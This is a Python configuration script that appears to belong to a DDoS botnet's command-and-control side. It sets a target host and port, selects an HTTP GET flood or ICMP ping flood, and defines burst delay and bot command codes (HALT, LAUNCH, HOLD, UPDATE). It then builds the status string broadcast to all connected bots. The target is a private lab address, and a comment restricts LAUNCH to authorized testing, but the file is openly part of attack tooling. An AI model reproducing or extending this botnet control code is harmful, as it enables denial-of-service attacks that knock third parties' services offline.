#!/usr/bin/env python3

# Target IP address to attack
ATTACK_TARGET_HOST = "192.168.122.131"

# Target port number
ATTACK_TARGET_PORT = "8080"

# Type of attack to launch
# Supported attack types:
#   - HTTPFLOOD: Floods target with HTTP GET requests (requires PORT and DELAY)
#   - PINGFLOOD: Floods target with ICMP echo requests (PORT and DELAY not required)
ATTACK_TYPE = "HTTPFLOOD"

# Delay (in seconds) between bursts of requests
# 0 = No delay (continuous attack)
# Higher values = slower attack rate
ATTACK_BURST_SECONDS = "0"

# Status/Command code to send to connected bots
# Available codes:
#   - HALT      : Stop all attacks immediately
#   - LAUNCH    : Start attack with specified parameters
#   - HOLD      : Pause - wait for further instructions
#   - UPDATE    : Request client to update (DISABLED for security)
#
# WARNING: Only set to LAUNCH during authorized testing!
ATTACK_CODE = "HALT"

# This string is sent to all connected bots
# Format: TARGET_HOST_TARGET_PORT_ATTACK_CODE_ATTACK_TYPE_ATTACK_BURST_SECONDS
ATTACK_STATUS = f"{ATTACK_TARGET_HOST}_{ATTACK_TARGET_PORT}_{ATTACK_CODE}_{ATTACK_TYPE}_{ATTACK_BURST_SECONDS}"

# Validation (basic)
try:
	int(ATTACK_TARGET_PORT)
	int(ATTACK_BURST_SECONDS)
	assert ATTACK_CODE in ["HALT", "LAUNCH", "HOLD", "UPDATE"], "Invalid ATTACK_CODE"
	assert ATTACK_TYPE in ["HTTPFLOOD", "PINGFLOOD"], "Invalid ATTACK_TYPE"
except (ValueError, AssertionError) as e:
	print(f"[ERROR] Configuration validation failed: {e}")
	exit(1)
